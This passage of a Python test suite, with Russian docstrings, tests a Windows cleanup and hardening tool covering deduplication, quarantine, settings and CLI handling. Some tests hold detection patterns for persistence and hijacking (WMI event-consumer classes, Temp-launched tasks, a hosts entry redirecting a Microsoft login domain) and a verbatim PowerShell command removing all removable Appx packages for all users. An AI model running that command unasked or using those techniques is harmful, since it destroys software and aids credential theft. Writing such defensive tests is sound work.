            return 'junction'
    except Exception:
        pass
    raise primary


@test
def t_symlink_not_followed():
    """Проверка отказа от обхода ссылок-каталогов: fs.dir_size/iter_tree (без SKIP).

    Ссылка на каталог с файлом не даёт ни размера, ни учтённых файлов;
    iter_tree помечает её как 'link', а не 'file'. v3.8.1: на Windows без
    прав администратора вместо symlink создаётся junction (репарс-точка,
    ловится is_reparse) — оба вида ссылок обязаны распознаваться и не
    обходиться, без пропуска теста.
    """
    tmp = tempfile.mkdtemp(prefix='dc_link_')
    link = None
    try:
        real = os.path.join(tmp, 'real')
        os.makedirs(real)
        with open(os.path.join(real, 'f.txt'), 'w') as f:
            f.write('secret')
        root = os.path.join(tmp, 'root')
        os.makedirs(root)
        link = os.path.join(root, 'link')
        kind = _make_dir_link(real, link)
        size, files, dirs, trunc = fs.dir_size(root)
        assert size == 0 and files == 0, (kind, size, files)
        kinds = {k for k, p, s in fs.iter_tree(root)}
        assert 'link' in kinds and 'file' not in kinds, (kind, kinds)
    finally:
        # ссылка удаляется сама (rmdir не заходит в цель), затем rmtree
        if link:
            try:
                os.rmdir(link)
            except OSError:
                pass
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_hardlink_engine():
    """Проверка жёстких ссылок: Engine.execute с action='hardlink'.

    Дубликат заменяется жёсткой ссылкой на сохраняемый файл: freed равен
    размеру 2048, dup остаётся на диске той же inode (samefile, nlink>=2),
    содержимое keep не меняется. Работает и на NT (CreateHardLinkW), и на
    POSIX (os.link) — fs.hardlink кроссплатформенный с v3.7.1.
    """
    tmp = tempfile.mkdtemp(prefix='dc_hl_')
    try:
        app = make_app(tmp)
        keep = os.path.join(tmp, 'keep.bin')
        dup = os.path.join(tmp, 'dup.bin')
        with open(keep, 'wb') as f:
            f.write(os.urandom(2048))
        with open(dup, 'wb') as f:
            f.write(os.urandom(2048))
        f = Finding(module='M43', kind='file', target=dup, size=2048, action='hardlink',
                    extra={'keep': keep})
        st = app.engine.execute(f)
        assert st['status'] == 'done' and st['freed'] == 2048, st
        # Дубликат заменён ссылкой на keep: путь жив, inode общий.
        assert os.path.exists(dup) and os.path.exists(keep)
        assert os.path.samefile(dup, keep), 'дубликат не стал жёсткой ссылкой на keep'
        assert os.stat(dup).st_nlink >= 2, 'nlink должен показывать общую inode'
        with open(keep, 'rb') as fh:
            assert len(fh.read()) == 2048
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_prune_empty_dirs():
    """Проверка удаления пустых каталогов: AppCore._prune_empty_dirs.

    Пустые вложенные цепочки a/b/c и x удаляются (не менее 3 каталогов),
    ветка keep с файлом сохраняется.
    """
    tmp = tempfile.mkdtemp(prefix='dc_prune_')
    try:
        app = make_app(tmp)
        base = os.path.join(tmp, 'AppData', 'Local', 'Temp')
        for sub in (('a', 'b', 'c'), ('x',), ('keep',)):
            os.makedirs(os.path.join(base, *sub), exist_ok=True)
        with open(os.path.join(base, 'keep', 'f.txt'), 'w') as f:
            f.write('data')
        import core.expander as ex
        orig = app.expander.all_temp
        app.expander.all_temp = lambda: [base]
        try:
            removed = app._prune_empty_dirs()
        finally:
            app.expander.all_temp = orig
        assert removed >= 3
        assert not os.path.exists(os.path.join(base, 'a'))
        assert not os.path.exists(os.path.join(base, 'x'))
        assert os.path.isdir(os.path.join(base, 'keep'))
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_quarantine_embedded_path():
    """Проверка вложенного пути в шифрограмме карантина.

    Путь и данные упакованы префиксом длины (4 байта little-endian) и
    после encrypt/decrypt_bytes извлекаются без искажений.
    """
    key = os.urandom(32)
    path = r'C:\Program Files\Suspicious\pup.exe'
    data = b'MZpayload'
    payload = len(path.encode()).to_bytes(4, 'little') + path.encode() + data
    blob = quarantine.encrypt_bytes(key, payload)
    out = quarantine.decrypt_bytes(key, blob)
    plen = int.from_bytes(out[:4], 'little')
    assert out[4:4 + plen].decode() == path
    assert out[4 + plen:] == data


@test
def t_no_artifacts_on_init():
    """Проверка отсутствия артефактов при инициализации: AppCore.

    После создания и begin_run соблюдён zero-trace: data_root равен None,
    в tmp пусто, карантин — MemoryVault, путь настроек не задан.
    """
    tmp = tempfile.mkdtemp(prefix='dc_init_')
    try:
        app = AppCore(silent=True, progress=NullProgress(), admin=False)
        app.begin_run('L1')
        # zero-trace: на диске не появляется НИЧЕГО — ни папок, ни файлов
        assert app.data_root is None
        assert os.listdir(tmp) == []
        assert type(app.vault).__name__ == 'MemoryVault'
        assert app.settings.path is None
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_recycle_clean_dry():
    """Проверка очистки корзины в сухом режиме: clean_recycle_bin.

    При dry_run счётчики total и done равны 1, freed равен размеру
    находки без фактического удаления.
    """
    tmp = tempfile.mkdtemp(prefix='dc_rc_')
    try:
        app = make_app(tmp, dry=True)
        from modules.junk_files import clean_recycle_bin
        f = Finding(module='M03', kind='dir', target=os.path.join(tmp, '$Recycle.Bin'), size=100)
        r = clean_recycle_bin(app, [f])
        assert r.total == 1 and r.done == 1 and r.freed == 100
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_preflight_guard():
    """Проверка предзапусковой точки восстановления: preflight_restore_point.

    На не-Windows вызов возвращает None (точек восстановления нет), на
    Windows — выполняется без исключений для модулей уровня 1.
    """
    tmp = tempfile.mkdtemp(prefix='dc_pf_')
    try:
        app = make_app(tmp)
        mods = by_level(1)
        if os.name != 'nt':
            assert app.preflight_restore_point(mods) is None
        else:
            app.preflight_restore_point(mods)
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_dedup_scan():
    """Проверка поиска дубликатов: storage.scan_dedup.

    Два одинаковых файла в Downloads и Documents дают одну находку с
    действием hardlink, где keep — любой из дублей.
    """
    tmp = tempfile.mkdtemp(prefix='dc_dd_')
    try:
        data = os.urandom(4096)
        d1 = os.path.join(tmp, 'Downloads')
        d2 = os.path.join(tmp, 'Documents')
        os.makedirs(d1)
        os.makedirs(d2)
        with open(os.path.join(d1, 'file.iso'), 'wb') as f:
            f.write(data)
        with open(os.path.join(d2, 'file_copy.iso'), 'wb') as f:
            f.write(data)

        class FakeExp:
            """Фейковый экспандер путей для t_dedup_scan.

            Подменяет app.expander: profile_paths возвращает tmp как
            единственный профиль, чтобы scan_dedup искал дубли в тесте.
            """
            def profile_paths(self):
                """Заглушка экспандера: все профили сводятся к tmp.

                Возвращает список с единственным корнем tmp, имитируя
                каталоги пользователя для поиска дублей.
                """
                return [tmp]
        app = make_app(tmp)
        app.settings.set('min_dedup_size', 1024)
        app.expander = FakeExp()
        res = storage.scan_dedup(app)
        hard = [f for f in res if f.action == 'hardlink']
        assert len(hard) == 1, [f.target for f in res]
        assert hard[0].extra['keep'].endswith('file.iso') or hard[0].extra['keep'].endswith('file_copy.iso')
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_dedup_keep_priority():
    """Проверка приоритета сохранения дублей: storage._keep_priority.

    Из пары одинаковых файлов приоритетнее копия в Documents: она
    остаётся оригиналом. mtime задаётся ЯВНО через os.utime (v3.7.4):
    на Windows тестовый каталог сам лежит в ...\\AppData\\Local\\Temp,
    штраф Temp получают ОБА пути, и при равных метках времени решает
    порядок создания файлов — запись b второй делала b «свежее» и тест
    падал. Фиксированные метки дают одинаковый детерминированный
    результат на любой файловой системе.
    """
    tmp = tempfile.mkdtemp(prefix='dc_kp_')
    try:
        a = os.path.join(tmp, 'Documents_a', 'x.bin')
        b = os.path.join(tmp, 'Temp_b', 'x.bin')
        os.makedirs(os.path.dirname(a))
        os.makedirs(os.path.dirname(b))
        now = time.time()
        for p, ts in ((b, now - 3600), (a, now)):
            with open(p, 'wb') as f:
                f.write(os.urandom(64))
            os.utime(p, (ts, ts))
        ordered = storage._keep_priority([b, a])
        assert ordered[0] == a, ordered
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_scanner_run_clean():
    """Проверка выполнения чистки модуля: run_module_clean.

    Единственная находка M01 удаляется: total и done по 1, failed 0,
    freed равен 300, файл исчезает с диска.
    """
    tmp = tempfile.mkdtemp(prefix='dc_sc_')
    try:
        app = make_app(tmp)
        p = os.path.join(tmp, 't.tmp')
        with open(p, 'w') as f:
            f.write('zzz' * 100)
        mod = get_mod('M01')
        findings = [Finding(module='M01', kind='file', target=p, size=300)]
        from core.scanner import run_module_clean
        r = run_module_clean(app, mod, findings)
        assert r.total == 1 and r.done == 1 and r.failed == 0
        assert not os.path.exists(p)
        assert r.freed == 300
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_scan_async():
    """Проверка асинхронного сканирования: scan_modules_async.

    Модули M01 и M45 сканируются параллельно; результат — словарь со
    списками находок по обоим ключам.
    """
    tmp = tempfile.mkdtemp(prefix='dc_as_')
    try:
        app = make_app(tmp)
        from core.scanner import scan_modules_async
        mods = by_keys(['M01', 'M45'])
        res, errs = scan_modules_async(app, mods)
        assert set(res.keys()) == {'M01', 'M45'}
        assert isinstance(res['M01'], list) and isinstance(res['M45'], list)
    finally:
        shutil.rmtree(tmp, ignore_errors=True)




@test
def t_settings_flow():
    """Проверка поведения настроек: Settings (только RAM, без файлов).

    Умолчания читаются, set/get работают, save — no-op, load отдаёт те
    же данные; сессии независимы, clean_fields вычищает неизвестные
    ключи и сохраняет blocklist, reset возвращает умолчания. Файлов
    конфигурации нет (zero-trace); экспорт/импорт существуют только как
    явные CLI-утилиты сессии (v3.7.2, см. t_cli_settings_flow).
    """
    # v3.4: настройки полностью автоматические — только RAM, без файлов.
    # v3.7.2: экспорт/импорт вернулись как явные CLI-утилиты (--export-settings
    # и --import-settings), но файлов конфигурации по-прежнему нет.
    s = Settings()
    assert s.get('level') == DEFAULT_SETTINGS['level']
    s.set('level', 3)
    assert s.get('level') == 3
    assert s.save() is None  # no-op: на диск не пишем
    assert s.load() is s.data
    s2 = Settings()
    assert s2.get('level') == DEFAULT_SETTINGS['level']  # сессии независимы
    s2.set('blocklist', ['/tmp/keep'])
    s2.set('custom_unknown_key', 1)
    s2.clean_fields()
    assert s2.get('blocklist') == ['/tmp/keep']  # известные ключи остаются
    assert s2.get('custom_unknown_key') is None  # неизвестные вычищаются
    s2.reset()
    assert s2.get('level') == DEFAULT_SETTINGS['level']
    assert not hasattr(s2, 'export_to') and not hasattr(s2, 'import_from')


@test
def t_brain_plan_levels():
    """Проверка планов автопилота по уровням: Brain.plan.

    План уровня 3 строго больше плана уровня 1, постоянные анализаторы
    ALWAYS_ON входят в оба, на L1 добавляется бонусный M83; opt-in
    M05/M38 попадают в план только с allow_highrisk.
    """
    # Автопилот: план уровня — стандартный набор + постоянные анализаторы;
    # opt-in модули не выполняются без --allow-highrisk на любом уровне.
    from core.brain import ALWAYS_ON, Brain
    app = AppCore(silent=True, progress=NullProgress(), admin=False)
    p1 = Brain(app, level=1).plan()
    p3 = Brain(app, level=3).plan()
    k1 = {m['key'] for m in p1}
    k3 = {m['key'] for m in p3}
    assert k1 < k3
    for must in ALWAYS_ON:
        assert must in k1 and must in k3, must
    assert 'M83' in k1  # бонус L1: архивы
    assert 'M05' not in k3 and 'M38' not in k3
    ph = Brain(app, level=3, allow_highrisk=True).plan()
    assert {'M05', 'M38'} <= {m['key'] for m in ph}


@test
def t_brain_decide_buckets():
    """Проверка взвешенных решений: Brain.decide/weigh.

    Безопасные находки уходят в auto, опасные — в confirm, отчётные —
    в report со совпадающими счётчиками; weigh даёт 'auto' с весом не
    менее 0.5 для low-риска и 'confirm' для high.
    """
    # Модель взвешенных решений: безопасное — авто, опасное — подтверждение,
    # помеченные report и защищённые — только отчёт.
    from core.brain import Brain
    from core.model import Finding
    app = AppCore(silent=True, progress=NullProgress(), admin=False)
    brain = Brain(app, level=2)
    low = {'key': 'M01', 'risk': 'low'}
    high = {'key': 'M28', 'risk': 'high'}
    fm = {
        'M01': [Finding(module='M01', kind='file', target='/tmp/a', size=10 * 2**20, action='delete')],
        'M28': [Finding(module='M28', kind='file', target='/tmp/b', size=5 * 2**20, action='delete')],
        'M29': [Finding(module='M29', kind='note', target='/tmp/c', action='report')],
    }
    plan = brain.decide(fm)
    assert any(f.target == '/tmp/a' for f in plan['auto']['M01'])
    assert any(f.target == '/tmp/b' for f in plan['confirm']['M28'])
    assert any(f.target == '/tmp/c' for f in plan['report']['M29'])
    s = plan['stats']
    assert s['auto'][0] == 1 and s['confirm'][0] == 1 and s['report'][0] == 1
    score, dec = brain.weigh(fm['M01'][0], low)
    assert dec == 'auto' and score >= 0.5
    score, dec = brain.weigh(fm['M28'][0], high)
    assert dec == 'confirm'  # опасное никогда не чистится молча


@test
def t_brain_tune_workers():
    """Проверка автотюнинга потоков: Brain.tune.

    Число потоков остаётся в границах 2..12 и применяется к
    app.scan_workers; два жёстких диска урезают пул максимум до 4.
    """
    # Автотюнинг: потоки в разумных пределах, HDD режет пул.
    from core.brain import Brain
    app = AppCore(silent=True, progress=NullProgress(), admin=False)
    brain = Brain(app, level=2)
    w = brain.tune()
    assert 2 <= w <= 12
    assert app.scan_workers == w
    brain.profile_data['hdd'] = 2
    brain.workers = 0
    assert brain.tune() <= 4


@test
def t_parse_module_selection():
    """Проверка разбора выбора модулей: parse_module_selection.

    Диапазон 'M01-M03,M45' разворачивается в четыре ключа, 'all' даёт
    все модули, регистр ввода ('m12') не важен.
    """
    import DeepClean
    assert DeepClean.parse_module_selection('M01-M03,M45') == ['M01', 'M02', 'M03', 'M45']
    assert DeepClean.parse_module_selection('all') == [m['key'] for m in MODULES]
    assert DeepClean.parse_module_selection('m12') == ['M12']


@test
def t_cli_parser():
    """Проверка CLI-парсера: build_parser.

    Флаги --silent/--level/--allow-highrisk/--yes, --dry-run/--modules,
    --purge-quarantine/--no-elevate и --smart разбираются корректно;
    утилиты сессии v3.7.2 (--report/--report-file/--rollback/
    --keep-backups-days/--export-settings/--import-settings/
    --reset-settings/--expert) тоже принимаются парсером.
    """
    import DeepClean
    p = DeepClean.build_parser()
    a = p.parse_args(['--silent', '--level', 'L1', '--allow-highrisk', '--yes'])
    assert a.silent and a.level == 'L1' and a.allow_highrisk and a.yes
    b = p.parse_args(['--dry-run', '--modules', 'M01,M02'])
    assert b.dry_run and b.modules == 'M01,M02'
    c = p.parse_args(['--purge-quarantine', '--no-elevate'])
    assert c.purge_quarantine and c.no_elevate
    d = p.parse_args(['--smart', '--dry-run'])
    assert d.smart and d.dry_run
    # Утилиты сессии (v3.7.2): значения и значения по умолчанию.
    r0 = p.parse_args(['--report'])
    assert r0.report == 'auto' and r0.report_file is None
    r1 = p.parse_args(['--report', 'C:/logs/rep.txt'])
    assert r1.report == 'C:/logs/rep.txt'
    r2 = p.parse_args(['--report-file', 'rep.txt'])
    assert r2.report_file == 'rep.txt' and r2.report is None
    rb = p.parse_args(['--rollback', 'last'])
    assert rb.rollback == 'last'
    kb = p.parse_args(['--keep-backups-days', '14'])
    assert kb.keep_backups_days == 14
    es = p.parse_args(['--export-settings', 'out.json', '--import-settings', 'in.json',
                       '--reset-settings', '--expert'])
    assert es.export_settings == 'out.json' and es.import_settings == 'in.json'
    assert es.reset_settings is True and es.expert is True
    # Комбинация утилит с прогоном уровня.
    combo = p.parse_args(['--import-settings', 'in.json', '--level', 'L2', '--yes', '--report'])
    assert combo.level == 'L2' and combo.yes and combo.report == 'auto'


@test
def t_cli_settings_flow():
    """Проверка экспорта/импорта/сброса настроек: DeepClean-утилиты сессии.

    export_settings пишет JSON с разделом settings; import_settings
    применяет известные ключи (типы сверяются с заводскими), игнорирует
    неизвестные и отвергает чужие типы; битый JSON даёт отказ; reset
    возвращает заводские значения и чистит исключения путей.
    """
    import DeepClean
    tmp = tempfile.mkdtemp(prefix='dc_csflow_')
    try:
        app = make_app(tmp)
        app.settings.set('min_dedup_size', 555555)
        app.settings.set('dry_run', True)
        app.add_excludes([os.path.join(tmp, 'skipme')])
        path = os.path.join(tmp, 'settings.json')
        assert DeepClean.export_settings(app, path)
        with open(path, encoding='utf-8') as f:
            data = json.load(f)
        assert data['settings']['min_dedup_size'] == 555555 and data['settings']['dry_run'] is True
        # Импорт в свежую сессию: значения и исключения путей переносятся.
        app2 = make_app(tmp)
        ok, note = DeepClean.import_settings(app2, path)
        assert ok, note
        assert app2.settings.get('min_dedup_size') == 555555 and app2.settings.get('dry_run') is True
        want_ex = os.path.normcase(os.path.abspath(os.path.join(tmp, 'skipme')))
        assert want_ex in app2._excludes_nc, 'исключения путей не применились'
        # Неизвестный ключ игнорируется, чужой тип отвергается.
        data['settings']['malicious_key'] = 'x'
        data['settings']['level'] = 'не число'
        with open(path, 'w', encoding='utf-8') as f:
            json.dump(data, f, ensure_ascii=False)
        ok2, note2 = DeepClean.import_settings(app2, path)
        assert ok2 and 'malicious_key' in note2 and 'level' in note2, note2
        assert app2.settings.get('malicious_key') is None
        assert app2.settings.get('level') == 2, 'ключ с чужим типом не должен применяться'
        # Битый JSON и не-JSON-объект — отказ без исключений.
        bad = os.path.join(tmp, 'bad.json')
        with open(bad, 'w', encoding='utf-8') as f:
            f.write('{oops')
        assert DeepClean.import_settings(app2, bad)[0] is False
        arr = os.path.join(tmp, 'arr.json')
        with open(arr, 'w', encoding='utf-8') as f:
            json.dump([1, 2], f)
        assert DeepClean.import_settings(app2, arr)[0] is False
        # Сброс: настройки к заводским, исключения очищены.
        assert DeepClean.reset_session_settings(app2)
        assert app2.settings.get('min_dedup_size') == DEFAULT_SETTINGS['min_dedup_size']
        assert app2.settings.get('dry_run') is False and app2._excludes_nc == []
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_cli_rollback_session():
    """Проверка отката карантина: DeepClean.rollback_quarantine.

    Файл уходит в RAM-карантин (оригинал удаляется); list показывает
    таблицу; восстановление по qid и last возвращает файл на место и
    забирает объект из карантина; несуществующий ID — код 5.
    """
    import DeepClean
    tmp = tempfile.mkdtemp(prefix='dc_rb_')
    try:
        app = make_app(tmp)
        legacy = os.path.join(tmp, 'no_such_legacy')  # каталога нет — диск не читается
        assert DeepClean.rollback_quarantine(app, 'list', legacy_root=legacy) == 0
        src = os.path.join(tmp, 'victim.bin')
        with open(src, 'wb') as f:
            f.write(b'payload-data' * 64)
        rec = app.vault.quarantine(src)
        assert rec and rec['qid'] and not os.path.exists(src), 'файл не ушёл в карантин'
        # list видит объект; восстановление по qid возвращает файл.
        assert DeepClean.rollback_quarantine(app, 'list', legacy_root=legacy) == 0
        code = DeepClean.rollback_quarantine(app, rec['qid'], legacy_root=legacy)
        assert code == 0 and os.path.isfile(src), 'файл не восстановлен по qid'
        with open(src, 'rb') as f:
            assert f.read() == b'payload-data' * 64, 'содержимое изменилось'
        assert app.vault.items_meta() == [], 'объект должен исчезнуть из карантина'
        # Повторное помещение + last; несуществующий ID — 5.
        rec2 = app.vault.quarantine(src)
        assert rec2 and DeepClean.rollback_quarantine(app, 'last', legacy_root=legacy) == 0
        assert os.path.isfile(src)
        assert DeepClean.rollback_quarantine(app, 'deadbeef', legacy_root=legacy) == 5
        # keep_backups: пустой карантин чистится без ошибок, квота применилась.
        n, freed = DeepClean.keep_backups(app, 7, legacy_root=legacy)
        assert n == 0 and freed == 0 and app.settings.get('quarantine_days') == 7
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_cli_report_generation():
    """Проверка файла-отчёта сессии: DeepClean.save_session_report.

    Отчёт содержит версию, историю прогонов, карантин и настройки;
    maybe_save_report молчит без флагов и пишет по --report-file;
    в нечитаемое место — None без исключений.
    """
    import DeepClean
    from core.consts import VERSION
    tmp = tempfile.mkdtemp(prefix='dc_rep_')
    try:
        app = make_app(tmp)
        app.run_history = [{'time': '12:00:01', 'level': 'L2', 'found': 5, 'freed': 4096,
                            'elapsed': 3.0, 'errors': 0}]
        path = os.path.join(tmp, 'sub', 'rep.txt')
        out = DeepClean.save_session_report(app, path)
        assert out == path and os.path.isfile(path)
        with open(path, encoding='utf-8') as f:
            text = f.read()
        assert VERSION in text and 'L2' in text and 'НАСТРОЙКИ СЕССИИ' in text
        assert 'Файл создан по запросу (--report).' in text
        # maybe_save_report: без флагов — молчок; с --report-file — файл.
        p = DeepClean.build_parser()
        assert DeepClean.maybe_save_report(app, p.parse_args([])) is None
        p2 = os.path.join(tmp, 'rep2.txt')
        got = DeepClean.maybe_save_report(app, p.parse_args(['--report-file', p2]))
        assert got == p2 and os.path.isfile(p2)
        # --report без значения — путь по умолчанию рядом с программой.
        p3 = p.parse_args(['--report'])
        assert DeepClean.report_path_from_args(p3).endswith('.txt')
        assert DeepClean.report_path_from_args(p.parse_args(['--report-file', 'x.txt'])) == 'x.txt'
        # Недоступный путь изолируется: None, без исключений (путь — каталог).
        assert DeepClean.save_session_report(app, tmp) is None
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_expert_mode_plan():
    """Проверка экспертного режима: opt-in модули в плане Brain.

    Обычный план L2 не содержит opt-in модулей (M05/M38 исключены —
    сохранность точек отката и Store); с expert=True они входят в план,
    а базовый набор не сужается.
    """
    from core.brain import Brain
    tmp = tempfile.mkdtemp(prefix='dc_exp_')
    try:
        app = make_app(tmp, level=2)
        base = Brain(app, level=2, allow_highrisk=False).plan()
        expert = Brain(app, level=2, allow_highrisk=False, expert=True).plan()
        base_keys = {m['key'] for m in base}
        expert_keys = {m['key'] for m in expert}
        assert not any(m['opt_in'] for m in base), 'без флагов opt-in быть не должно'
        assert base_keys <= expert_keys, 'эксперт не должен сужать план'
        assert expert_keys - base_keys, 'эксперт должен добавлять opt-in модули'
        assert any(m['opt_in'] for m in expert)
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_task_suspicious():
    """Проверка подозрительности задач планировщика: suspicious_task.

    Запуск из Temp помечается подозрительным, из Program Files — нет,
    задача без xml даёт (False, '').
    """
    from core.tasksched import suspicious_task
    xml_bad = '<Task><Actions><Exec><Command>C:\\Users\\u\\AppData\\Local\\Temp\\svc.exe</Command></Exec></Actions></Task>'
    xml_ok = '<Task><Actions><Exec><Command>C:\\Program Files\\App\\app.exe</Command></Exec></Actions></Task>'
    assert suspicious_task({'xml': xml_bad})[0] is True
    assert suspicious_task({'xml': xml_ok})[0] is False
    assert suspicious_task({}) == (False, '')


@test
def t_wmi_audit_classlist():
    """Проверка классов WMI-аудита: WMI_AUDIT_CLASSES.

    Компоненты персистентных подписок (__EventFilter,
    CommandLineEventConsumer, __FilterToConsumerBinding) должны входить
    в список аудита.
    """
    from core.consts import WMI_AUDIT_CLASSES
    assert '__EventFilter' in WMI_AUDIT_CLASSES
    assert 'CommandLineEventConsumer' in WMI_AUDIT_CLASSES
    assert '__FilterToConsumerBinding' in WMI_AUDIT_CLASSES


@test
def t_appx_verbatim_commands():
    """Проверка дословных PowerShell-команд удаления Appx.

    APX_OFFICE_CMD сносит только пакеты Microsoft.Office, APX_ALL_CMD —
    все нефреймворковые и удаляемые пакеты; строки заданы дословно.
    """
    from core.consts import APX_ALL_CMD, APX_OFFICE_CMD
    assert APX_OFFICE_CMD == 'Get-AppxPackage -AllUsers *Microsoft.Office* | Remove-AppxPackage -AllUsers'
    assert APX_ALL_CMD == ('Get-AppxPackage -AllUsers | Where-Object {$_.IsFramework -eq $false -and '
                           "$_.NonRemovable -eq $false} | Remove-AppxPackage -AllUsers")


@test
def t_engine_unknown_action():
    """Проверка отказа от неизвестного действия: Engine.execute.

    Finding с action='nosuch' должен вызывать исключение UnknownAction,
    а не выполняться молча.
    """
    tmp = tempfile.mkdtemp(prefix='dc_ua_')
    try:
        app = make_app(tmp)
        from core.actions import UnknownAction
        try:
            app.engine.execute(Finding(module='M99', kind='x', target='y', action='nosuch'))
            ok = False
        except UnknownAction:
            ok = True
        assert ok
    finally:
        shutil.rmtree(tmp, ignore_errors=True)




@test
def t_finding_defaults():
    """Проверка умолчаний модели Finding.

    Без явных полей находка получает риск low, действие delete, пустой
    extra и размер 0.
    """
    f = Finding(module='M01', kind='file', target='x')
    assert f.risk == 'low' and f.action == 'delete' and f.extra == {} and f.size == 0


@test
def t_normalize_name():
    """Проверка нормализации имён: normalize_name.

    Знаки препинания и пробелы отбрасываются, регистр приводится к
    нижнему: 'Advanced System Care!' даёт 'advancedsystemcare'.
    """
    assert normalize_name('Advanced System Care!') == 'advancedsystemcare'
    assert normalize_name('Chrome (64-bit)') == 'chrome64bit'




@test
def t_size_bucket():
    """Проверка бакетов размеров: size_bucket.

    Мегабайт попадает в меньший бакет, чем гигабайт, нулевой размер
    даёт бакет 0.
    """
    from modules.util import size_bucket
    assert size_bucket(2**20) < size_bucket(2**30)
    assert size_bucket(0) == 0


@test
def t_engine_exec_action():
    """Проверка действия exec: Engine.execute.

    Запуск внешней команды из extra.cmd (python3 или cmd echo) с
    таймаутом завершается статусом 'done'.
    """
    tmp = tempfile.mkdtemp(prefix='dc_ex_')
    try:
        app = make_app(tmp)
        cmd = ['python3', '-c', 'print(1)'] if os.name != 'nt' else ['cmd', '/c', 'echo 1']
        f = Finding(module='M25', kind='net', target='test', action='exec', extra={'cmd': cmd, 'timeout': 30})
        st = app.engine.execute(f)
        assert st['status'] == 'done'
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_findings_integrated_m45():
    """Проверка интегрированной диагностики: scan_diagnostics (M45).

    Скан возвращает хотя бы одну находку, и все они имеют
    action='report'.
    """
    tmp = tempfile.mkdtemp(prefix='dc_diag_')
    try:
        app = make_app(tmp)
        from modules.system import scan_diagnostics
        out = scan_diagnostics(app)
        assert len(out) >= 1 and all(f.action == 'report' for f in out)
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_ghostdev_parse_blocks():
    """Проверка разбора фантомных устройств: ghostdev.parse_blocks/_norm.

    Из текста pnputil извлекаются 2 записи; для отключённого устройства
    заполняются instance и cls с problem 0, для проблемного — код 28 и
    текст 'драйверы не установлены'.
    """
    from core import ghostdev
    text = ('Instance ID:                USB\\VID_1111&PID_2222\\3333\r\n'
            'Device Description:         Test Ghost Mouse\r\n'
            'Class Name:                 HIDClass\r\n'
            'Status:                     Disconnected\r\n'
            '\r\n'
            'Instance ID:                ROOT\\BAD\\0000\r\n'
            'Device Description:         Unknown Device\r\n'
            'Class Name:                 System\r\n'
            'Status:                     Problem\r\n'
            'Problem Code:               28\r\n')
    recs = ghostdev.parse_blocks(text)
    assert len(recs) == 2
    g = ghostdev._norm(recs[0])
    assert g['instance'] == 'USB\\VID_1111&PID_2222\\3333' and g['cls'] == 'HIDClass'
    assert g['problem'] == 0
    p = ghostdev._norm(recs[1])
    assert p['problem'] == 28 and 'драйверы не установлены' in p['problem_text']


@test
def t_hardening_hosts_audit():
    """Проверка аудита файла hosts: hardening.parse_hosts_lines.

    Разбираются все 3 записи; подмена критичного домена
    login.microsoftonline.com внешним IP помечается подозрительной,
    DEFAULT_HOSTS содержит localhost.
    """
    from core import hardening
    lines = ('# hosts\r\n127.0.0.1 localhost\r\n'
             '91.203.12.34 login.microsoftonline.com\r\n'
             '0.0.0.0 ads.example.com\r\n')
    entries = hardening.parse_hosts_lines(lines)
    assert len(entries) == 3
    suspicious = [e for e in entries
                  if any(n in hardening.HOSTS_CRITICAL_DOMAINS for n in e[2])]
    assert len(suspicious) == 1 and suspicious[0][1] == '91.203.12.34'
    assert 'localhost' in hardening.DEFAULT_HOSTS


@test
def t_hardening_firewall_parse():
    """Проверка разбора правил брандмауэра: parse_firewall_rules.

    Английский и русский вывод netsh дают 2 правила; разрешающее правило
    из Temp распознаётся по имени, действию allow и пути программы.
    """
    from core import hardening
    text = ('Rule Name:                Bad Temp Rule\r\n'
            'Enabled:                  Yes\r\n'
            'Direction:                In\r\n'
            'Program:                  C:\\Users\\x\\AppData\\Local\\Temp\\svc.exe\r\n'
            'Action:                   Allow\r\n'
            '\r\n'
            'Имя правила:              Нормальное\r\n'
            'Программа:                C:\\Program Files\\App\\app.exe\r\n'
            'Действие:                 Блокировать\r\n')
    rules = hardening.parse_firewall_rules(text)
    assert len(rules) == 2
    assert rules[0]['name'] == 'Bad Temp Rule' and 'allow' in rules[0]['action'].lower()
    assert rules[1]['name'] == 'Нормальное'
    low = rules[0]['program'].lower()
    assert '\\temp\\' in low


@test
def t_diskan_analyze_and_bar():
    """Проверка анализа диска и шкалы: diskan.bar/analyze/child_sizes.

    Шкала bar рисует 18 символов от точек к решёткам; analyze считает
    общий размер 4097 при 2 файлах без усечения и собирает top_dirs и
    top_files, child_sizes даёт тот же итог с каталогом big первым.
    """
    from core import diskan
    assert diskan.bar(0) == '.' * 18
    assert diskan.bar(100) == '#' * 18
    assert len(diskan.bar(50)) == 18
    tmp = tempfile.mkdtemp(prefix='dc_dsk_')
    try:
        big = os.path.join(tmp, 'big')
        os.makedirs(os.path.join(big, 'sub'), exist_ok=True)
        with open(os.path.join(big, 'sub', 'f.bin'), 'wb') as f:
            f.write(b'x' * 4096)
        with open(os.path.join(tmp, 'small.txt'), 'wb') as f:
            f.write(b'y')
        res = diskan.analyze(tmp, top_dirs=5, top_files=5, min_file_size=0, deadline=time.monotonic() + 30)
        assert res['total'] == 4097 and res['files'] == 2 and not res['truncated']
        big_entry = [t for t in res['top_dirs'] if t[1] == big]
        assert big_entry and big_entry[0][0] == 4096
        assert all(sz <= 4096 for sz, _p in res['top_dirs'])
        assert res['top_files'][0][1].endswith('f.bin')
        children, total = diskan.child_sizes(tmp, deadline_sec=10)
        assert total == 4097 and children[0]['name'] == 'big'
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_diskan_find_folders():
    """Проверка поиска каталогов: diskan.find_folders.

    Подстрока 'alpha' без учёта регистра находит Alpha_Game_Data и
    alpha_cache на разных уровнях вложенности; отсутствующая подстрока
    даёт пустой список.
    """
    from core import diskan
    tmp = tempfile.mkdtemp(prefix='dc_find_')
